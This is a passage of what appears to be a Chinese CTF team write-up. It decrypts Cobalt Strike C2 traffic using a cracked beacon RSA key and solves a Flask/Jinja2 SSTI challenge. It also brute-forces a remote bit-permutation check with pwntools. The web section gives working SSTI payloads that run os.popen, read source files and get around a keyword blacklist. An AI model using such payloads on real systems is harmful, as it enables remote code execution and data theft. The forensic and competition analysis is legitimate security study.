0x
0033
 process
-
inject
-
execute 
0x
0003
 0x
0080
 '
\x01\x02\x03\x04
'

0x
0034
 process
-
inject
-
allocation
-
method 
0x
0001
 0x
0002
 0

0x
0000

Guessing Cobalt Strike version: 
4.3
 (
max
 0x
0046
)

Sanity check Cobalt Strike config: 
OK

Sleep mask 
64
-
bit 
4.2
 deobfuscation routine found: 
0x
0000ff40
 (
LSFIF
: 
b
't3E;'
)
```

pubkey是DER，转换为PEM

```
openssl
 rsa
 -inform
 DER
 -pubin
 -in
 <(
python
 -c
 'import binascii; hex_string = "30819e300d06092a864886f70d010101050003818c00308188028180525e1781f2f02d132a7818a6d269baddbf39352c8d20290ec2294fbe4d77e6549ef4766d8b0e1620000adfbd7aff99cd72f05623eb0def202265cf631dd895acd5e981da8424c03a295895c8194a31641f2eecd5a8715ca89cdbf9433c5d437538767666c3bdb0f8629555375b574fe408a94ae82f92960085d416374f1654b302030100010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"; import sys; sys.stdout.buffer.write(binascii.unhexlify(hex_string))' )
 -outform
 PEM
 -out
 publickey.pem
```

```
-----BEGIN
 PUBLIC
 KEY-----

MIGeMA0GCSqGSIb3DQEBAQUAA4GMADCBiAKBgFJeF4Hy8C0TKngYptJput2/OTUs

jSApDsIpT75Nd+ZUnvR2bYsOFiAACt+9ev+ZzXLwViPrDe8gImXPYx3YlazV6YHa

hCTAOilYlcgZSjFkHy7s1ahxXKic2/lDPF1DdTh2dmbDvbD4YpVVN1tXT+QIqUro

L5KWAIXUFjdPFlSzAgMBAAE
=

-----END
 PUBLIC
 KEY-----
```

我猜可能是CS远端服务器用私钥加密了，然后我们肉鸡用公钥解密，要不然说不通，结果我猜对了（见下图）

图源： https://www.freebuf.com/articles/network/407982.html

图源： https://www.freebuf.com/articles/network/407982.html

接着用RsaCtfTool爆私钥

Loading GitHub project...

```
-----BEGIN
 RSA
 PRIVATE
 KEY-----

MIICWgIBAAKBgFJeF4Hy8C0TKngYptJput2/OTUsjSApDsIpT75Nd+ZUnvR2bYsO

FiAACt+9ev+ZzXLwViPrDe8gImXPYx3YlazV6YHahCTAOilYlcgZSjFkHy7s1ahx

XKic2/lDPF1DdTh2dmbDvbD4YpVVN1tXT+QIqUroL5KWAIXUFjdPFlSzAgMBAAEC

gYApWVrrvY2c0zZKu/VjQ/ivQUPy0b63GmVyS1Lg8frzAiAaESnE2Pl6bwsGbxTE

I+3jeYuE1IdWOAeMnKPhY80fOSgws6vSri7CcxnMUEEn3AMw4YSwBIaBGkdLnfxf

pbS/kUUb/z7/A1SRtNq1n4hZYinnG2NpUuiO1WqwHqOGoQJBAJE14+VVt8ONGIZ1

qIf4cqAnAmtonPhyDNdYZQC0IlxNzyixo/lnlTc80b3jYUA4w8GGQQZea70op4RS

fIJV420CQQCRNePlVbfDjRiGdaiH+HKgJwJraJz4cgzXWGUAtCJcTc8osaP5Z5U3

PNG942FAOMPBhkEGXmu9KKeEUnyCVeSfAkB6vJQuKe+zaDVMoXKbyxIH8DEJXFkh

XjUgZ+SnXZqVbmclPFEe48Cp+cxGtkRjJhfAIZwgp/pk3lIJdDctay9ZAkAhlDeu

CcNj6hXYyg592tsO49ZwZhGedik4Bw3cOsuTUr7r5yBHBUgBLQRHh/QuOLIz50rU

ITOC24rZU4XNUfV7AkAipEfvmXf4RaJLlIoWZe/XkNXpGcsYIeaedUv29xqaNAbA

7HhEs3twu6+G0QP1YuAPNp28FNoe52XfJhVWTw1D

-----END
 RSA
 PRIVATE
 KEY-----
```

然后转成der格式，在变成hex，变成下面这一堆

```
3082025a020100028180525e1781f2f02d132a7818a6d269baddbf39352c8d20290ec2294fbe4d77e6549ef4766d8b0e1620000adfbd7aff99cd72f05623eb0def202265cf631dd895acd5e981da8424c03a295895c8194a31641f2eecd5a8715ca89cdbf9433c5d437538767666c3bdb0f8629555375b574fe408a94ae82f92960085d416374f1654b3020301000102818029595aebbd8d9cd3364abbf56343f8af4143f2d1beb71a65724b52e0f1faf302201a1129c4d8f97a6f0b066f14c423ede3798b84d4875638078c9ca3e163cd1f392830b3abd2ae2ec27319cc504127dc0330e184b00486811a474b9dfc5fa5b4bf91451bff3eff035491b4dab59f88596229e71b636952e88ed56ab01ea386a10241009135e3e555b7c38d188675a887f872a027026b689cf8720cd7586500b4225c4dcf28b1a3f96795373cd1bde3614038c3c18641065e6bbd28a784527c8255e36d0241009135e3e555b7c38d188675a887f872a027026b689cf8720cd7586500b4225c4dcf28b1a3f96795373cd1bde3614038c3c18641065e6bbd28a784527c8255e49f02407abc942e29efb368354ca1729bcb1207f031095c59215e352067e4a75d9a956e67253c511ee3c0a9f9cc46b644632617c0219c20a7fa64de520974372d6b2f590240219437ae09c363ea15d8ca0e7ddadb0ee3d67066119e762938070ddc3acb9352beebe720470548012d044787f42e38b233e74ad4213382db8ad95385cd51f57b024022a447ef9977f845a24b948a1665efd790d5e919cb1821e69e754bf6f71a9a3406c0ec7844b37b70bbaf86d103f562e00f369dbc14da1ee765df2615564f0d43
```

下一步要提取metadata，用的是 https://github.com/minhangxiaohui/CSthing/blob/master/cs-decrypt-metadata_V0_0_1/cs-decrypt-metadata.py

这里后面的那个 SLHAIOj8/1icVtP6fImtJz6B6wR0t/XwLg1G0Y3AxoxnseBfPONxoyjAWCCOH84IJULnCZZrO7cIRxJPS2PtmDD4MvD8/PIpoW8Gj8536vhwd+tyXjNKyLNyNYcj+JgO4N5FTnKtkONgv7KnsMjJC3E0eI0ctqmZll8SrXLUS9k= 是来自流量包的Cookie

```
python
 metadata.py
 -p
 "3082025a020100028180525e1781f2f02d132a7818a6d269baddbf39352c8d20290ec2294fbe4d77e6549ef4766d8b0e1620000adfbd7aff99cd72f05623eb0def202265cf631dd895acd5e981da8424c03a295895c8194a31641f2eecd5a8715ca89cdbf9433c5d437538767666c3bdb0f8629555375b574fe408a94ae82f92960085d416374f1654b3020301000102818029595aebbd8d9cd3364abbf56343f8af4143f2d1beb71a65724b52e0f1faf302201a1129c4d8f97a6f0b066f14c423ede3798b84d4875638078c9ca3e163cd1f392830b3abd2ae2ec27319cc504127dc0330e184b00486811a474b9dfc5fa5b4bf91451bff3eff035491b4dab59f88596229e71b636952e88ed56ab01ea386a10241009135e3e555b7c38d188675a887f872a027026b689cf8720cd7586500b4225c4dcf28b1a3f96795373cd1bde3614038c3c18641065e6bbd28a784527c8255e36d0241009135e3e555b7c38d188675a887f872a027026b689cf8720cd7586500b4225c4dcf28b1a3f96795373cd1bde3614038c3c18641065e6bbd28a784527c8255e49f02407abc942e29efb368354ca1729bcb1207f031095c59215e352067e4a75d9a956e67253c511ee3c0a9f9cc46b644632617c0219c20a7fa64de520974372d6b2f590240219437ae09c363ea15d8ca0e7ddadb0ee3d67066119e762938070ddc3acb9352beebe720470548012d044787f42e38b233e74ad4213382db8ad95385cd51f57b024022a447ef9977f845a24b948a1665efd790d5e919cb1821e69e754bf6f71a9a3406c0ec7844b37b70bbaf86d103f562e00f369dbc14da1ee765df2615564f0d43"
 "SLHAIOj8/1icVtP6fImtJz6B6wR0t/XwLg1G0Y3AxoxnseBfPONxoyjAWCCOH84IJULnCZZrO7cIRxJPS2PtmDD4MvD8/PIpoW8Gj8536vhwd+tyXjNKyLNyNYcj+JgO4N5FTnKtkONgv7KnsMjJC3E0eI0ctqmZll8SrXLUS9k="
```

得到rawkey、aeskey和hmackey

```
Encrypted metadata
: 
SLHAIOj8/1icVtP6fImtJz6B6wR0t/XwLg1G0Y3AxoxnseBfPONxoyjAWCCOH84IJULnCZZrO7cIRxJPS2PtmDD4MvD8/PIpoW8Gj8536vhwd+tyXjNKyLNyNYcj+JgO4N5FTnKtkONgv7KnsMjJC3E0eI0ctqmZll8SrXLUS9k=

Decrypted
:

Header
: 
0000beef

Datasize
: 
0000005d

Raw key
: 
28ab951fc96bcb93ec13cf9dd5f21373

 aeskey
: 
9fe14473479a283821241e2af78017e8

 hmackey
: 
1e3d54f1b9f0e106773a59b7c379a89d

charset
: 
03a8 ANSI/OEM Simplified Chinese (PRC, Singapore); Chinese Simplified (GB2312)

charset_oem
: 
03a8 ANSI/OEM Simplified Chinese (PRC, Singapore); Chinese Simplified (GB2312)

bid
: 
4350dfec 1129373676

pid
: 
0b50 2896

port
: 
0

flags
: 
0e

var1
: 
6

var2
: 
1

var3
: 
7600

var4
: 
0

var5
: 
1996621008

var6
: 
1996633200

var7
: 
2360912064

Field
: 
b'WIN-RRI9T9SN85D'

Field
: 
b'Administrator'

Field
: 
b'artifact.exe'
```

然后用这个提取traffic https://github.com/minhangxiaohui/CSthing/blob/master/cs-parse-http-traffic/cs-parse-http-traffic.py

```
python
 traffic.py
 -r
 28ab951fc96bcb93ec13cf9dd5f21373
 -Y
 "http.request.uri.path contains submit"
 cscs.pcapng
```

注意traffic.py的第489行要改编码方式（上面解密metadata里面有charset）

```
elif
 callback 
in
 [
17
, 
30
, 
32
]:

 oOutput.Line(callbackdata.decode(
"gb2312"
))
```

得到了如下的信息（HMAC打印是我加的用来调试的，原脚本没有）

```
(
venv
) 
➜
 CSCS
 python
 traffic.py
 -r
 28ab951fc96bcb93ec13cf9dd5f21373
 -Y
 "http.request.uri.path contains submit"
 cscs.pcapng

Packet
 number:
 6929

HTTP
 request
 POST

http://10.11.4.3:12345/submit.php?id
=1129373676

Length
 raw
 data:
 68

Calculated
 HMAC:
 b'19e493e351c9f631d6785d5c07eae9e3'

Provided
 HMAC:
 b'19e493e351c9f631d6785d5c07eae9e3'

Counter:
 2

Callback:
 30
 OUTPUT

win-rri9t9sn85d\administrator

Packet
 number:
 7279

HTTP
 request
 POST

http://10.11.4.3:12345/submit.php?id
=1129373676

Length
 raw
 data:
 356

Calculated
 HMAC:
 b'854dfa5777a23989286770da6e0444d0'

Provided
 HMAC:
 b'854dfa5777a23989286770da6e0444d0'

Counter:
 3

Callback:
 30
 OUTPUT

 驱动器
 C
 中的卷没有标签。

 卷的序列号是
 1870-3553

 C:\Users\Administrator\Desktop
 的目录

2024/12/16
 15:05
 <
DI
R
>
 .

2024/12/16
 15:05
 <
DI
R
>
 ..

2024/12/16
 15:05
 17,920
 artifact.exe

 1
 个文件
 17,920
 字节

 2
 个目录
 51,166,601,216
 可用字节

Packet
 number:
 9797

HTTP
 request
 POST

http://10.11.4.3:12345/submit.php?id
=1129373676

Length
 raw
 data:
 212

Calculated
 HMAC:
 b'890e75fcce939f1c8e0922ce5044bc3a'

Provided
 HMAC:
 b'890e75fcce939f1c8e0922ce5044bc3a'

Counter:
 4

Callback:
 22
 TODO

b
'\x00\x00\x00\x01'

----------------------------------------------------------------------------------------------------

C:\Users\Administrator\Desktop\*

D
 0
 12/16/2024
 15:05:42
 .

D
 0
 12/16/2024
 15:05:42
 ..

F
 17920
 12/16/2024
 15:05:30
 artifact.exe

F
 282
 08/23/2017
 14:18:35
 desktop.ini

----------------------------------------------------------------------------------------------------

Packet
 number:
 12142

HTTP
 request
 POST

http://10.11.4.3:12345/submit.php?id
=1129373676

Length
 raw
 data:
 260

Calculated
 HMAC:
 b'1b29173fd3308ff08d30b2a7d42132d4'

Provided
 HMAC:
 b'1b29173fd3308ff08d30b2a7d42132d4'

Counter:
 5

Callback:
 22
 TODO

b
'\x00\x00\x00\x02'

----------------------------------------------------------------------------------------------------

C:\Users\Administrator\Desktop\*

D
 0
 12/16/2024
 15:08:31
 .

D
 0
 12/16/2024
 15:08:31
 ..

F
 17920
 12/16/2024
 15:05:30
 artifact.exe

F
 282
 08/23/2017
 14:18:35
 desktop.ini

F
 349588
 12/16/2024
 15:08:31
 secret.pcapng

----------------------------------------------------------------------------------------------------

Callbacks
 summary:

 22
 TODO:
 2

 30
 OUTPUT:
 2
```

发现存在一个secret.pcapng，想想怎么提取，过滤http请求并按照请求大小排序

12133的包拿出来以后，把解密流量的逻辑拿出来发现可以解出来文件，但我找不到flag

```
import
 binascii

import
 hashlib

import
 hmac

from
 Crypto.Cipher 
import
 AES

# 固定 IV

CS_FIXED_IV
 =
 b
'abcdefghijklmnop'

class
 cCrypto
:

 def
 __init__
(self, rawkey
=
''
, hmacaeskeys
=
''
):

 """

 初始化解密对象

 :param rawkey: 原始密钥（16字节）

 :param hmacaeskeys: HMAC 和 AES 密钥（以冒号分隔）

 """

 self
.rawkey 
=
 rawkey

 self
.hmacaeskeys 
=
 hmacaeskeys

 if
 self
.rawkey 
!=
 ''
 and
 self
.rawkey 
!=
 'unknown'
:

 sha256digest 
=
 hashlib.sha256(binascii.a2b_hex(
self
.rawkey)).digest()

 self
.hmackey 
=
 sha256digest[
16
:]

 self
.aeskey 
=
 sha256digest[:
16
]

 elif
 self
.hmacaeskeys 
!=
 ''
 and
 self
.hmacaeskeys 
!=
 'unknown'
:

 self
.hmackey 
=
 binascii.a2b_hex(
self
.hmacaeskeys.split(
':'
)[
0
])

 self
.aeskey 
=
 binascii.a2b_hex(
self
.hmacaeskeys.split(
':'
)[
1
])

 else
:

 self
.hmackey 
=
 None

 self
.aeskey 
=
 None

 def
 Decrypt
(self, data):

 """

 解密数据

 :param data: 加密的字节数据

 :return: 解密后的数据

 """

 if
 self
.aeskey 
is
 None
:

 return
 data

 encryptedData 
=
 data[:
-
16
] 
# 数据去掉 HMAC 后的部分

 hmacSignatureMessage 
=
 data[
-
16
:] 
# HMAC 部分

 # 计算 HMAC 校验

 hmacSignatureCalculated 
=
 hmac.new(
self
.hmackey, encryptedData, hashlib.sha256).digest()[:
16
]

 print
(
f
"Calculated HMAC: 
{
binascii.b2a_hex(hmacSignatureCalculated)
}
"
)

 print
(
f
"Provided HMAC: 
{
binascii.b2a_hex(hmacSignatureMessage)
}
"
)

 if
 hmacSignatureMessage 
!=
 hmacSignatureCalculated:

 raise
 Exception
(
'HMAC signature invalid'
)

 # 使用 AES 进行解密

 cipher 
=
 AES
.new(
self
.aeskey, 
AES
.
MODE_CBC
, 
CS_FIXED_IV
)

 decryptedData 
=
 cipher.decrypt(encryptedData)

 return
 decryptedData

 def
 Encrypt
(self, data):

 """

 加密数据

 :param data: 明文数据

 :return: 加密后的数据

 """

 cipher 
=
 AES
.new(
self
.aeskey, 
AES
.
MODE_CBC
, 
CS_FIXED_IV
)

 encryptedData 
=
 cipher.encrypt(data)

 hmacSignatureCalculated 
=
 hmac.new(
self
.hmackey, encryptedData, hashlib.sha256).digest()[:
16
]

 return
 encryptedData 
+
 hmacSignatureCalculated

def
 decrypt_file
(input_filename, output_filename, rawkey):

 """

 解密文件内容

 :param input_filename: 输入加密文件

 :param output_filename: 输出解密后的文件

 :param rawkey: 用于解密的原始密钥

 """

 # 创建解密对象

 crypto 
=
 cCrypto(
rawkey
=
rawkey)

 # 读取文件数据

 with
 open
(input_filename, 
'rb'
) 
as
 f:

 encrypted_data 
=
 f.read()

 # 解密数据

 decrypted_data 
=
 crypto.Decrypt(encrypted_data)

 # 写入解密后的数据

 with
 open
(output_filename, 
'wb'
) 
as
 f:

 f.write(decrypted_data)

 print
(
f
"Decrypted data written to 
{
output_filename
}
"
)

# 解密文件

input_filename 
=
 '123.vir'
 # 提取的请求，提前删除了http头

output_filename 
=
 'out.pcap'
 # 解密后的文件保存路径

rawkey 
=
 '28ab951fc96bcb93ec13cf9dd5f21373'
 # 用于解密的密钥

decrypt_file(input_filename, output_filename, rawkey)
```

提取出来后还是找不到flag，看起来是个流量包

比赛时间到了，看看后面有没有其他师傅出了

### 赛后

已经有师傅出了，链接在下面

参考： https://www.snowywar.top/4527.html

参考： https://www.snowywar.top/4527.html

## [Web] Rank-I | @Ron

尝试rce

```
{{().__class__.__base__.__subclasses__()[80].__init__.__globals__.__builtins__['eval']('__import__("os").popen("ls ..").read()')}}
```

```
app

bin

boot

dev

etc

flagf149

home

lib

lib64

media

mnt

opt

proc

root

run

sbin

srv

start.sh

sys

tmp

usr

var
```

得知根目录下有flagf149文件应该是flag，直接读取读不了

```
{{().__class__.__base__.__subclasses__()[80].__init__.__globals__.__builtins__['eval']('open("app.py").read()')}}
```

拿到源代码:

```
from
 flask 
import
 Flask, request, render_template, render_template_string, redirect, url_for, abort

from
 urllib.parse 
import
 unquote

app 
=
 Flask(
__name__
)

phone 
=
 ''

def
 is_safe_input
(user_input):

 # unsafe_keywords = ['eval', 'exec', 'os', 'system', 'import', '__import__']

 unsafe_keywords 
=
 [
'flag'
,
'?'
,
'*'
,
'-'
,
'less'
,
'nl'
,
'tac'
,
'more'
,
'tail'
,
'od'
,
'grep'
,
'awd'
,
'sed'
,
'64'
,
'/'
,
'
%2f
'
,
'
%2F
'
]

 if
 any
(keyword 
in
 user_input 
for
 keyword 
in
 unsafe_keywords):

 # if user_input in unsafe_keywords:

 return
 True

 return
 False

@app.route
(
"/"
)

def
 index
():

 return
 render_template(
"index.html"
)

@app.route
(
"/login"
, 
methods
=
[
"POST"
])

def
 login
():

 global
 phone

 phone 
=
 request.form.get(
"phone_number"
)

 return
 render_template(
"login.html"
)

@app.route
(
"/cpass"
, 
methods
=
[
"POST"
])

def
 check
():

 global
 phone

 password 
=
 request.form.get(
"password"
)

 if
 is_safe_input(phone):

 return
 redirect(url_for(
'index'
))

 if
 phone 
!=
 "1686682318"
 and
 password 
!=
 "Happy_news_admin"
:

 return
 render_template_string(
'<!DOCTYPE html>
\

 <html lang="en">
\

 <head>
\

 <meta charset="UTF-8">
\

 <title>login failed</title>
\

 </head>
\

 <body>
\

 <script>alert("
{}
The number does not exist or the password is incorrect!") </script>
\

 <script>window.location.href = "/";</script>
\

 </body>
\

 </html>'
.format(phone))

 else
:

 return
 redirect(url_for(
'index'
))

if
 __name__
 ==
 '__main__'
:

 app.run(
host
=
"0.0.0.0"
, 
port
=
int
(
"5005"
), 
debug
=
True
)
```

查看源码发现过滤了 ['flag','?','*','-','less','nl','tac','more','tail','od','grep','awd','sed','64','/','%2f','%2F']

```
{{().__class__.__base__.__subclasses__()[80].__init__.__globals__.__builtins__['eval']('open(chr(47)+"fla"+"gf149").read()')}}
```

拿到flag

DASCTF{49467766377144059055627981055717}

DASCTF{49467766377144059055627981055717}

## [Reverse] BitDance | @Jeremiah

```
from
 pwn 
import
 *

# 设置日志级别为调试，以便看到详细的调试信息

context.log_level 
=
 'debug'

# 初始长度

i 
=
 1

while
 True
:

 try
:

 # 连接到远程服务器

 p 
=
 remote(
'139.155.126.78'
, 
16335
)

 # 发送由 '1' 重复 i 次组成的字符串

 payload 
=
 b
'1'
 *
 i

 p.sendlineafter(
b
'Welcome to dance:'
, payload)

 # 接收服务器的响应

 response 
=
 p.recvline().strip()

 print
(
f
"Sent 
{
i
}
 '1's, received: 
{
response
}
"
)

 # 检查响应是否不是 "Wrong length"

 if
 b
'Wrong length'
 not
 in
 response:

 print
(
f
"Success! Correct length found: 
{
i
}
"
)

 # 如果需要，可以在此处进一步处理响应

 break
 # 退出循环

 # 关闭当前连接

 p.close()

 # 增加发送长度

 i 
+=
 1

 except
 EOFError
:

 print
(
f
"Connection closed by remote server at length 
{
i
}
."
)

 p.close()

 i 
+=
 1

 except
 Exception
 as
 e:

 print
(
f
"An error occurred at length 
{
i
}
: 
{
e
}
"
)

 p.close()

 i 
+=
 1
```

题目是一个靶机，连上之后会出现 welcome to dance ,等待用户输入并判断输入的长度，错误会返回 Wrong length ,所以第一步先爆破了输入的长度，爆破得到长度为 96 并且会返回 Start from 0 ,后面还会返回非常多的hex数据，转换成ascll是大量的0和1，如图，大部分都是这种，需要关注的是红色字符

最后一段是 Check in with 后面跟的应该就是密文，计算了一下密文的长度是 768 ,刚好是96的 8 倍，再结合上面的01不难猜出是将我们的输入转成了8位二进制数进行判断，但是密文从二进制转成ascll之后并不是可见字符，说明校验中间会进行一层变换，现在要逆这个变换，前面提到的红色字符的生成方式是这样的

所以我们要提取出红色字符对应的值并拼接成一个字符串，总共是 768 位，与密文长度一致，其实就是我们输入的数据，我们需要发送多次数据进行对比，每次只改变一个位置的字符，并找出输入->输出的对应关系
这样就能找到输入和输出的映射关系，需要利用 7 个不同的字符来得到完整的映射关系表，下面分成了两个脚本来跑得到最后完整的映射表，第一个得到 offset = 2...7 的映射关系，第二个得到 offset = 1 的映射关系

```
from
 pwn 
import
 *

from
 concurrent.futures 
import
 ThreadPoolExecutor

def
 string_to_binary
(input_string):

 return
 ''
.join(
format
(
ord
(char), 
'08b'
) 
for
 char 
in
 input_string)

def
 char_diff
(a, b):

 result 
=
 []

 for
 i 
in
 range
(
len
(a)):

 if
 a[i] 
!=
 b[i]:

 print
(i, a[i], b[i])

 result.append(i)

 return
 result

def
 get_encode_string
(send):

 result 
=
 [
2
 for
 _ 
in
 range
(
768
)]

 p 
=
 remote(
'139.155.126.78'
, 
16335
)

 p.sendlineafter(
b
'Welcome to dance:'
, send.encode())

 p.recvline()

 p.recvline()

 for
 i 
in
 range
(
768
):

 line 
=
 p.recvline().replace(
b
'
\x1b
[0;32m'
, 
b
''
).replace(
b
'
\x1b
[0m
\n
'
, 
b
''
)

 pos 
=
 [i 
for
 i 
in
 range
(
len
(line)) 
if
 line[i:i 
+
 11
] 
==
 b
'
\x1b
[0m
\x1b
[0;31m'
][
0
]

 result[pos] 
=
 chr
(line[pos 
+
 11
])

 p.close()

 return
 ''
.join(result)

def
 process_single_character
(i, char, encode_base):

 send 
=
 '9'
 *
 i 
+
 char 
+
 '9'
 *
 (
95
 -
 i)

 encode 
=
 get_encode_string(send)

 diff 
=
 char_diff(encode_base, encode)

 assert
 len
(diff) 
==
 1

 num 
=
 i 
*
 8
 +
 1

 return
 num, diff[
0
]

if
 __name__
 ==
 '__main__'
:

 change_map 
=
 {
2
: 
523
, 
3
: 
100
, 
4
: 
295
, 
5
: 
435
, 
6
: 
168
, 
7
: 
199
, 
10
: 
310
, 
11
: 
744
, 
12
: 
127
, 
13
: 
254
, 
14
: 
623
, 
15
: 
221
, 
18
: 
625
, 
19
: 
316
, 
20
: 
731
, 
21
: 
635
, 
22
: 
718
, 
23
: 
229
, 
26
: 
438
, 
27
: 
12
, 
28
: 
99
, 
29
: 
503
, 
30
: 
136
, 
31
: 
204
, 
34
: 
241
, 
35
: 
526
, 
36
: 
621
, 
37
: 
450
, 
38
: 
491
, 
39
: 
24
, 
42
: 
734
, 
43
: 
125
, 
44
: 
719
, 
45
: 
406
, 
46
: 
209
, 
47
: 
458
, 
50
: 
519
, 
51
: 
263
, 
52
: 
504
, 
53
: 
403
, 
54
: 
22
, 
55
: 
142
, 
58
: 
400
, 
59
: 
274
, 
60
: 
547
, 
61
: 
657
, 
62
: 
611
, 
63
: 
107
, 
66
: 
559
, 
67
: 
697
, 
68
: 
228
, 
69
: 
660
, 
70
: 
545
, 
71
: 
757
, 
74
: 
477
, 
75
: 
665
, 
76
: 
307
, 
77
: 
448
, 
78
: 
662
, 
79
: 
566
, 
82
: 
466
, 
83
: 
462
, 
84
: 
645
, 
85
: 
451
, 
86
: 
215
, 
87
: 
317
, 
90
: 
285
, 
91
: 
716
, 
92
: 
601
, 
93
: 
106
, 
94
: 
646
, 
95
: 
712
, 
98
: 
126
, 
99
: 
232
, 
100
: 
380
, 
101
: 
622
, 
102
: 
364
, 
103
: 
677
, 
106
: 
405
, 
107
: 
641
, 
108
: 
460
, 
109
: 
654
, 
110
: 
203
, 
111
: 
84
, 
114
: 
537
, 
115
: 
683
, 
116
: 
674
, 
117
: 
492
, 
118
: 
498
, 
119
: 
372
, 
122
: 
546
, 
123
: 
167
, 
124
: 
256
, 
125
: 
50
, 
126
: 
760
, 
127
: 
386
, 
130
: 
515
, 
131
: 
181
, 
132
: 
570
, 
133
: 
284
, 
134
: 
721
, 
135
: 
587
, 
138
: 
246
, 
139
: 
581
, 
140
: 
379
, 
141
: 
346
, 
142
: 
123
, 
143
: 
722
, 
146
: 
725
, 
147
: 
694
, 
148
: 
767
, 
149
: 
499
, 
150
: 
440
, 
151
: 
447
, 
154
: 
705
, 
155
: 
575
, 
156
: 
425
, 
157
: 
608
, 
158
: 
583
, 
159
: 
512
, 
162
: 
755
, 
163
: 
663
, 
164
: 
507
, 
165
: 
399
, 
166
: 
698
, 
167
: 
337
, 
170
: 
624
, 
171
: 
382
, 
172
: 
648
, 
173
: 
299
, 
174
: 
439
, 
175
: 
329
, 
178
: 
29
, 
179
: 
210
, 
180
: 
538
, 
181
: 
140
, 
182
: 
673
, 
183
: 
388
, 
186
: 
738
, 
187
: 
113
, 
188
: 
314
, 
189
: 
325
, 
190
: 
69
, 
191
: 
112
, 
194
: 
555
, 
195
: 
289
, 
196
: 
432
, 
197
: 
656
, 
198
: 
765
, 
199
: 
81
, 
202
: 
149
, 
203
: 
111
, 
204
: 
85
, 
205
: 
610
, 
206
: 
170
, 
207
: 
586
, 
210
: 
390
, 
211
: 
710
, 
212
: 
281
, 
213
: 
630
, 
214
: 
480
, 
215
: 
419
, 
218
: 
352
, 
219
: 
476
, 
220
: 
293
, 
221
: 
527
, 
222
: 
593
, 
223
: 
0
, 
226
: 
375
, 
227
: 
8
, 
228
: 
133
, 
229
: 
166
, 
230
: 
83
, 
231
: 
354
, 
234
: 
344
, 
235
: 
313
, 
236
: 
334
, 
237
: 
528
, 
238
: 
758
, 
239
: 
303
, 
242
: 
530
, 
243
: 
259
, 
244
: 
746
, 
245
: 
268
, 
246
: 
248
, 
247
: 
560
, 
250
: 
7
, 
251
: 
487
, 
252
: 
224
, 
253
: 
669
, 
254
: 
185
, 
255
: 
54
, 
258
: 
150
, 
259
: 
214
, 
260
: 
61
, 
261
: 
474
, 
262
: 
495
, 
263
: 
98
, 
266
: 
453
, 
267
: 
157
, 
268
: 
728
, 
269
: 
412
, 
270
: 
227
, 
271
: 
176
, 
274
: 
497
, 
275
: 
152
, 
276
: 
465
, 
277
: 
679
, 
278
: 
153
, 
279
: 
252
, 
282
: 
218
, 
283
: 
340
, 
284
: 
544
, 
285
: 
280
, 
286
: 
619
, 
287
: 
286
, 
290
: 
455
, 
291
: 
270
, 
292
: 
217
, 
293
: 
549
, 
294
: 
233
, 
295
: 
724
, 
298
: 
269
, 
299
: 
261
, 
300
: 
249
, 
301
: 
751
, 
302
: 
58
, 
303
: 
428
, 
306
: 
67
, 
307
: 
165
, 
308
: 
31
, 
309
: 
79
, 
310
: 
739
, 
311
: 
119
, 
314
: 
179
, 
315
: 
162
, 
316
: 
671
, 
317
: 
374
, 
318
: 
109
, 
319
: 
290
, 
322
: 
187
, 
323
: 
481
, 
324
: 
208
, 
325
: 
732
, 
326
: 
243
, 
327
: 
554
, 
330
: 
640
, 
331
: 
43
, 
332
: 
689
, 
333
: 
578
, 
334
: 
16
, 
335
: 
597
, 
338
: 
196
, 
339
: 
514
, 
340
: 
147
, 
341
: 
444
, 
342
: 
305
, 
343
: 
300
, 
346
: 
684
, 
347
: 
740
, 
348
: 
693
, 
349
: 
754
, 
350
: 
23
, 
351
: 
258
, 
354
: 
132
, 
355
: 
421
, 
356
: 
257
, 
357
: 
717
, 
358
: 
101
, 
359
: 
398
, 
362
: 
34
, 
363
: 
40
, 
364
: 
359
, 
365
: 
637
, 
366
: 
250
, 
367
: 
56
, 
370
: 
182
, 
371
: 
720
, 
372
: 
667
, 
373
: 
353
, 
374
: 
423
, 
375
: 
573
, 
378
: 
41
, 
379
: 
626
, 
380
: 
197
, 
381
: 
91
, 
382
: 
30
, 
383
: 
5
, 
386
: 
639
, 
387
: 
469
, 
388
: 
35
, 
389
: 
726
, 
390
: 
427
, 
391
: 
752
, 
394
: 
478
, 
395
: 
122
, 
396
: 
251
, 
397
: 
558
, 
398
: 
595
, 
399
: 
664
, 
402
: 
612
, 
403
: 
213
, 
404
: 
484
, 
405
: 
418
, 
406
: 
102
, 
407
: 
201
, 
410
: 
628
, 
411
: 
692
, 
412
: 
743
, 
413
: 
308
, 
414
: 
696
, 
415
: 
540
, 
418
: 
552
, 
419
: 
19
, 
420
: 
496
, 
421
: 
370
, 
422
: 
510
, 
423
: 
502
, 
426
: 
681
, 
427
: 
407
, 
428
: 
762
, 
429
: 
20
, 
430
: 
632
, 
431
: 
501
, 
434
: 
279
, 
435
: 
4
, 
436
: 
584
, 
437
: 
574
, 
438
: 
708
, 
439
: 
3
, 
442
: 
414
, 
443
: 
415
, 
444
: 
383
, 
445
: 
175
, 
446
: 
321
, 
447
: 
238
, 
450
: 
454
, 
451
: 
319
, 
452
: 
599
, 
453
: 
88
, 
454
: 
335
, 
455
: 
457
, 
458
: 
659
, 
459
: 
763
, 
460
: 
339
, 
461
: 
617
, 
462
: 
709
, 
463
: 
649
, 
466
: 
713
, 
467
: 
500
, 
468
: 
627
, 
469
: 
28
, 
470
: 
331
, 
471
: 
650
, 
474
: 
506
, 
475
: 
311
, 
476
: 
244
, 
477
: 
46
, 
478
: 
173
, 
479
: 
756
, 
482
: 
655
, 
483
: 
385
, 
484
: 
620
, 
485
: 
567
, 
486
: 
156
, 
487
: 
146
, 
490
: 
690
, 
491
: 
222
, 
492
: 
585
, 
493
: 
471
, 
494
: 
589
, 
495
: 
231
, 
498
: 
193
, 
499
: 
488
, 
500
: 
130
, 
501
: 
695
, 
502
: 
636
, 
503
: 
144
, 
506
: 
220
, 
507
: 
750
, 
508
: 
348
, 
509
: 
73
, 
510
: 
592
, 
511
: 
748
, 
514
: 
389
, 
515
: 
205
, 
516
: 
17
, 
517
: 
392
, 
518
: 
192
, 
519
: 
672
, 
522
: 
212
, 
523
: 
202
, 
524
: 
48
, 
525
: 
511
, 
526
: 
129
, 
527
: 
539
, 
530
: 
191
, 
531
: 
10
, 
532
: 
151
, 
533
: 
449
, 
534
: 
108
, 
535
: 
358
, 
538
: 
145
, 
539
: 
430
, 
540
: 
72
, 
541
: 
652
, 
542
: 
391
, 
543
: 
60
, 
546
: 
336
, 
547
